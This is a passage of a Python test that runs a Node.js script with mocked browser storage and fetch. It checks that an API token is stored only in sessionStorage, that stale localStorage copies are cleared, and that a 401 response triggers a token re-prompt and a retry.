    localStorage: lsB,
    sessionStorage: ssB,
    Headers, FormData, Blob, URLSearchParams,
    syncServerVersion: () => {},
    fetch: async () => ({ status: 200, headers: { get: () => "" } }),
  };
  vm.createContext(ctxB);
  vm.runInContext(combined, ctxB);

  // Scenario C: 401 response clears BOTH sessionStorage and any injected localStorage, prompts new token into sessionStorage only
  const lsC = makeStorage({ "moltskin.api_token": "reappeared_legacy" });
  const ssC = makeStorage({ "moltskin.api_token": "expired_tok" });
  const authHeadersSeen = [];
  let callNum = 0;
  const ctxC = {
    document: { querySelector: () => null, getElementById: () => null },
    window: { prompt: () => "rotated_tok" },
    localStorage: lsC,
    sessionStorage: ssC,
    Headers, FormData, Blob, URLSearchParams,
    syncServerVersion: () => {},
    fetch: async (_url, init) => {
      callNum += 1;
      authHeadersSeen.push(init.headers.get("Authorization"));
      if (callNum === 1) {
        // Re-inject legacy localStorage right before 401 to verify 401 handler wipes both storages
        lsC.setItem("moltskin.api_token", "stale_ls_before_401");
        return { status: 401, headers: { get: () => "" } };
      }
      return { status: 200, headers: { get: () => "" } };
    },
  };
  vm.createContext(ctxC);
  vm.runInContext(combined, ctxC);
  const respC = await ctxC.authedFetch("/api/v1/profiles");

  console.log(JSON.stringify({
    a_token: ctxA.window.__MOLTSKIN_API_TOKEN__,
    a_prompts: promptsA.length,
    a_ls: lsA.dump(),
    a_ss: ssA.dump(),
    b_token: ctxB.window.__MOLTSKIN_API_TOKEN__,
    b_prompts: promptsB.length,
    b_ls: lsB.dump(),
    b_ss: ssB.dump(),
    c_status: respC.status,
    c_headers: authHeadersSeen,
    c_ls: lsC.dump(),
    c_ss: ssC.dump(),
  }));
}

runCase().catch((err) => { console.error(err); process.exit(1); });
"""
    res = _run_node(script)
    # Scenario A assertions
    assert res["a_token"] == "fresh_session_tok"
    assert res["a_prompts"] == 1
    assert "moltskin.api_token" not in res["a_ls"]
    assert res["a_ss"].get("moltskin.api_token") == "fresh_session_tok"
    # Scenario B assertions
    assert res["b_token"] == "existing_tab_tok"
    assert res["b_prompts"] == 0
    assert "moltskin.api_token" not in res["b_ls"]
    assert res["b_ss"].get("moltskin.api_token") == "existing_tab_tok"
    # Scenario C assertions
    assert res["c_status"] == 200
    assert res["c_headers"] == ["Bearer expired_tok", "Bearer rotated_tok"]
    assert "moltskin.api_token" not in res["c_ls"]
    assert res["c_ss"].get("moltskin.api_token") == "rotated_tok"
